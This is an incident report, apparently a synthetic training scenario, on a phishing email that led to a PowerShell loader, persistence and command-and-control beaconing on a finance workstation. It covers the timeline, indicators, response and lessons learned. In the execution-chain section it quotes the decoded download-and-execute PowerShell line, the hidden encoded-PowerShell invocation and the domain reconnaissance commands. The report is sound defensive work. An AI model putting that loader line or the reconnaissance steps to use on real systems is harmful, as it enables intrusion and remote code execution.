# Incident Report IR-2026-0417

**Phishing-delivered loader and C2 establishment on a finance workstation**

| | |
| --- | --- |
| **Incident ID** | IR-2026-0417 |
| **Severity** | High |
| **Status** | Closed — eradicated, monitoring |
| **Detected** | 2026-07-14 09:34 IST |
| **Contained** | 2026-07-14 09:51 IST |
| **Eradicated** | 2026-07-14 14:20 IST |
| **Analyst** | Hemanth Kori |
| **Affected** | 1 host (`HL-FIN-014`), 1 user (`r.donnelly`), 3 further recipients unaffected |

---

## 1. Executive summary

A member of the finance team received an invoice-themed phishing email from a
lookalike domain, followed the link, and opened a shortcut file disguised as a
PDF inside a downloaded archive. The shortcut launched an encoded PowerShell
command that pulled a second-stage binary, established persistence via a Run
key, ran three domain reconnaissance commands, and began beaconing to external
infrastructure on a 60-second interval.

**Dwell time from click to C2 was 3 minutes 41 seconds. Time from C2 to
detection was 10 minutes 19 seconds.**

No credentials were confirmed harvested and no lateral movement was observed.
The account held no privileged group membership, which is the main reason this
did not become a larger incident. That was luck rather than design: the same
email reached three other mailboxes and one of them belongs to a member of the
domain administrators group.

The single control that would have prevented delivery is a DMARC policy of
`quarantine` or `reject` on our own domain. The message failed SPF and DMARC
and was delivered anyway, because our published policy is `p=none`.

---

## 2. Timeline

All times IST (UTC+1), 2026-07-14. Sources in the right column, files under `evidence/`.

| Time | Event | Source |
| --- | --- | --- |
| 09:12:41 | Phishing email delivered to 4 recipients. `spf=fail`, `dkim=none`, `dmarc=fail`. Gateway allows it: sender domain not on any blocklist and DMARC policy is `p=none`. | `mail-gateway.log` |
| 09:19:04 | `r.donnelly` follows the link to `harbourline-invoices.com`. | `proxy.log` |
| 09:19:31 | `Statement_INV-2026-4471.zip` downloaded (184 KB). | `proxy.log` |
| 09:19:44 | Archive written to Downloads by Chrome. | Sysmon EID 11 |
| 09:20:51 | Archive opened. Contents extracted to Temp: `Statement_INV-2026-4471.pdf.lnk`. **Double extension.** | Sysmon EID 11 |
| 09:21:02 | `.lnk` executed. `explorer.exe` spawns `cmd.exe`, which spawns encoded PowerShell. | Sysmon EID 1 |
| 09:21:58 | Second stage retrieved from `45.144.30.112/upd/svc.dat` over cleartext HTTP, using a BITS user agent. | `proxy.log` |
| 09:21:59 | `svchelper.exe` written to `AppData\Roaming\Microsoft\Windows\`. | Sysmon EID 11 |
| 09:22:04 | `svchelper.exe` executed. | Sysmon EID 1 |
| 09:22:07 | Persistence: Run key `HKCU\...\CurrentVersion\Run\WindowsHelper`. | Sysmon EID 13 |
| 09:22:19 | Recon: `whoami /groups` | Sysmon EID 1 |
| 09:22:26 | Recon: `net group "Domain Admins" /domain` | Sysmon EID 1 |
| 09:22:41 | Recon: `nltest /domain_trusts /all_trusts` | Sysmon EID 1 |
| 09:23:12 | First C2 callout to `cdn-telemetry-eu.net` (185.62.188.94:443). | Sysmon EID 3 |
| 09:23–10:02 | Beaconing continues at a fixed 60-second interval. | `proxy.log` |
| 09:34 | **Detected.** Alert fires on `explorer.exe` → `cmd.exe` → encoded PowerShell. | EDR |
| 09:51 | Host network-isolated. User account password reset, sessions revoked. | Response |
| 11:48 | Remaining 3 copies of the email purged from mailboxes. | `mail-gateway.log` |
| 14:20 | Host reimaged. Eradication confirmed. | Response |

---

## 3. Initial access analysis

`tools/triage.py` scores the message 100/100. The findings that carry the weight:

**Lookalike domain.** The sender is `billing@harbourline-invoices.com`. Our
domain is `harbourline.ie`. Reading quickly in a preview pane, in a thread
about an invoice, "harbourline-invoices" is more convincing than the real thing.

**Authentication failed across the board.** `spf=fail`, `dkim=none`,
`dmarc=fail`. The gateway logged all three and delivered anyway. This is not a
gateway bug — it is doing exactly what our DMARC record tells it to do.

**Reply-To split.** `From:` is the lookalike domain, `Reply-To:` is
`accounts.recovery@mailfence.com`. Replies leave for free webmail. This is
standard for invoice fraud: the sending domain is disposable, the mailbox is
where the conversation actually happens.

**The link carries the target's username.** `...&u=rdonnelly`. The landing page
is personalised per recipient, which is a credential-harvesting pattern.

**Pressure, with a deadline and a consequence.** "34 days past terms", "final
notice", "referral to collections at close of business today". Aimed at a
finance mailbox where an overdue invoice is a plausible thing to receive.

The sender used display name `Harbourline Accounts Payable` and signed as
"Sean Whelan, Accounts Payable". There is no Sean Whelan at this company. The
recipient did not know that, which is a reasonable thing not to know.

---

## 4. Execution chain

```
outlook  ->  chrome            link followed, archive downloaded
             explorer.exe      archive opened, .lnk extracted
               cmd.exe         /c powershell -w hidden -ep bypass -enc <base64>
                 powershell    downloads 45.144.30.112/upd/svc.dat
                   svchelper.exe
                     |- Run key persistence      HKCU\...\Run\WindowsHelper
                     |- whoami /groups
                     |- net group "Domain Admins" /domain
                     |- nltest /domain_trusts /all_trusts
                     `- 185.62.188.94:443        60s beacon
```

The decoded PowerShell:

```powershell
IEX (New-Object Net.WebClient).DownloadString('http://45.144.30.112/upd/svc.dat')
```

Nothing novel. `-w hidden -ep bypass -enc` is the most common loader form there
is, which is precisely why the EDR rule caught it. The detection did not fire
on the phishing email, the download, the archive, or the shortcut. It fired on
a process ancestry that had no business existing: `explorer.exe` spawning
`cmd.exe` spawning encoded PowerShell.

**Three separate opportunities to catch this passed before the one that worked.**

---

## 5. Indicators of compromise

| Type | Value | Note |
| --- | --- | --- |
| Domain | `harbourline-invoices[.]com` | sender and landing page |
| Domain | `cdn-telemetry-eu[.]net` | C2 |
| IPv4 | `45.144.30.112` | sending MTA and stage-2 host |
| IPv4 | `185.62.188.94` | C2 |
| Email | `billing@harbourline-invoices[.]com` | envelope sender |
| Email | `accounts.recovery@mailfence[.]com` | Reply-To |
| URL | `hxxps://harbourline-invoices[.]com/portal/statement?ref=INV-2026-4471&u=rdonnelly` | lure |
| URL | `hxxp://45.144.30.112/upd/svc.dat` | stage 2 |
| SHA256 | `9f2c1d77a4be3315c0e8a41bb9d5e2f6083a7c14d9e0b2f5a6c3d81e47f0b9aa` | `Statement_INV-2026-4471.zip` |
| SHA256 | `3b91f0a2c85d47e19f6a0c2db83e5417ca9d0f6b21e84c7d3a5f9b0e6c1d8472` | `Statement_INV-2026-4471.pdf.lnk` |
| SHA256 | `e7d4a90b16c8f3521d0e94a7bb6c25f8931d0a4e7c62b85f0d139ae4c7b21f60` | `svchelper.exe` |
| Path | `%APPDATA%\Microsoft\Windows\svchelper.exe` | stage 2 on disk |
| Registry | `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\WindowsHelper` | persistence |

---

## 6. MITRE ATT&CK mapping

| Tactic | Technique | Evidence |
| --- | --- | --- |
| Initial Access | T1566.002 Phishing: Spearphishing Link | lookalike domain, link to archive |
| Execution | T1204.002 User Execution: Malicious File | `.pdf.lnk` opened by the user |
| Execution | T1059.001 Command and Scripting Interpreter: PowerShell | `-enc` loader |
| Execution | T1059.003 Windows Command Shell | `cmd.exe /c` wrapper |
| Defense Evasion | T1027 Obfuscated Files or Information | base64-encoded command |
| Defense Evasion | T1036.007 Masquerading: Double File Extension | `.pdf.lnk` |
| Persistence | T1547.001 Registry Run Keys | `Run\WindowsHelper` |
| Discovery | T1033 System Owner/User Discovery | `whoami /groups` |
| Discovery | T1069.002 Domain Groups | `net group "Domain Admins"` |
| Discovery | T1482 Domain Trust Discovery | `nltest /domain_trusts` |
| C2 | T1071.001 Application Layer Protocol: Web | HTTPS beacon |
| C2 | T1105 Ingress Tool Transfer | `svc.dat` over HTTP |

---

## 7. Response actions

**Containment (09:51, 17 minutes after detection)**

1. `HL-FIN-014` network-isolated via EDR.
2. `r.donnelly` password reset, all sessions and refresh tokens revoked.
3. `45.144.30.112`, `185.62.188.94`, `cdn-telemetry-eu.net` and
   `harbourline-invoices.com` blocked at perimeter and DNS.

**Eradication**

4. Host reimaged from known-good. No attempt at surgical removal: the loader
   ran with an interactive token and had 13 minutes unmonitored, so the machine
   could not be trusted.
5. Remaining three copies of the email purged from mailboxes (11:48). None of
   the other three recipients interacted with it — proxy logs show no requests
   to the lure domain from any other host.

**Recovery**

6. Host returned to service 14:20. User's data restored from backup.
7. Seven days of enhanced monitoring on the account and host. No recurrence.

---

## 8. Root cause

**Immediate cause:** a user opened a shortcut file disguised as a PDF.

**Underlying cause: the message should never have reached a mailbox.** It
failed SPF and DMARC. The gateway logged both failures and delivered it, because
our published DMARC policy is `p=none` — which explicitly instructs receivers to
take no action on failure. We are running the monitoring stage of a DMARC
rollout that was never finished.

Blaming the click is the easy read and the wrong one. The user did what a
finance mailbox is for: they opened an invoice chase from something that looked
like their own company, on a message that arrived without a warning banner.

---

## 9. Recommendations

| # | Action | Priority | Rationale |
| --- | --- | --- | --- |
| 1 | Move DMARC from `p=none` to `p=quarantine`, then `p=reject` | **Critical** | Single control that stops this class of message at the door |
| 2 | External-sender banner on all inbound mail | High | The lookalike works because nothing marked it as outside |
| 3 | Block `.lnk`, `.iso`, `.img` inside archives at the gateway | High | Removes the delivery mechanism, not just this sample |
| 4 | Alert on `explorer.exe` → `cmd.exe`/`powershell.exe` with `-enc` | High | The rule that caught this is not deployed fleet-wide |
| 5 | Register and monitor lookalike domains of `harbourline.ie` | Medium | Cheap; also catches the next campaign at registration |
| 6 | Constrained Language Mode for non-admin users | Medium | Breaks `IEX DownloadString` without breaking legitimate scripts |
| 7 | Targeted invoice-fraud briefing for finance | Medium | Generic annual training did not cover this pattern |
| 8 | Alert on new `HKCU\...\Run` values writing to `%APPDATA%` | Medium | Would have fired at 09:22:07, 12 minutes before actual detection |

---

## 10. What I would do differently

Isolation happened 17 minutes after the alert. Most of that was me confirming
the process tree was really malicious before pulling a finance workstation off
the network mid-morning. I think that hesitation was wrong. `-enc` PowerShell
spawned from `explorer.exe` is not ambiguous, and isolation is reversible in a
way that 17 more minutes of C2 access is not.

I also did not check the other three recipients until after containment. That
was the right order — the confirmed compromise came first — but I should have
handed the mailbox check to someone else in parallel rather than doing it
serially. One of those three recipients is a domain administrator. If they had
clicked at 09:20 as well, I would not have known until 11:48.

---

*All hosts, users, domains and hashes in this report are synthetic. The scenario
is constructed to exercise a realistic detection and response workflow end to
end; no real organisation or person is described.*
